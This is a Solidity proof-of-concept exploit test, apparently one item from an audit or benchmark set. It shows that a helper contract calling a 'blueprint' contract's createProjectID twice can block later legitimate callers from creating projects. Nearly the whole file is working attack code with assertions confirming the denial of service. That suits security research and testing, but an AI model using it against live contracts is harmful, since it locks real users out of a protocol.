// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintCreate_190_L01_r1 {
    function createProjectID() external returns (bytes32);
}

contract LoopCaller_190_L01_r1 {
    function createTwice(address bp) external returns (bytes32 firstId, bool secondReverted) {
        firstId = IBlueprintCreate_190_L01_r1(bp).createProjectID();
        try IBlueprintCreate_190_L01_r1(bp).createProjectID() returns (bytes32) {
            secondReverted = false;
        } catch {
            secondReverted = true;
        }
    }
}

contract Exploit_190_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));

        LoopCaller_190_L01_r1 caller = new LoopCaller_190_L01_r1();
        _attacker(address(caller));

        address legit = address(0xBEEF);
        vm.prank(legit);
        bool okBefore = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeCall(IBlueprintCreate_190_L01_r1.createProjectID, ())
        );
        assertTrue(okBefore, "legitimate createProjectID before attack failed");

        (bytes32 firstId, bool secondReverted) = caller.createTwice(address(blueprint));
        assertTrue(firstId != bytes32(0), "first project not created");
        assertTrue(secondReverted, "second createProjectID did not revert");

        address legit2 = address(0xCAFE);
        vm.prank(legit2);
        bool okAfter = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeCall(IBlueprintCreate_190_L01_r1.createProjectID, ())
        );
        assertFalse(okAfter, "fresh legitimate createProjectID was not blocked");
    }
}
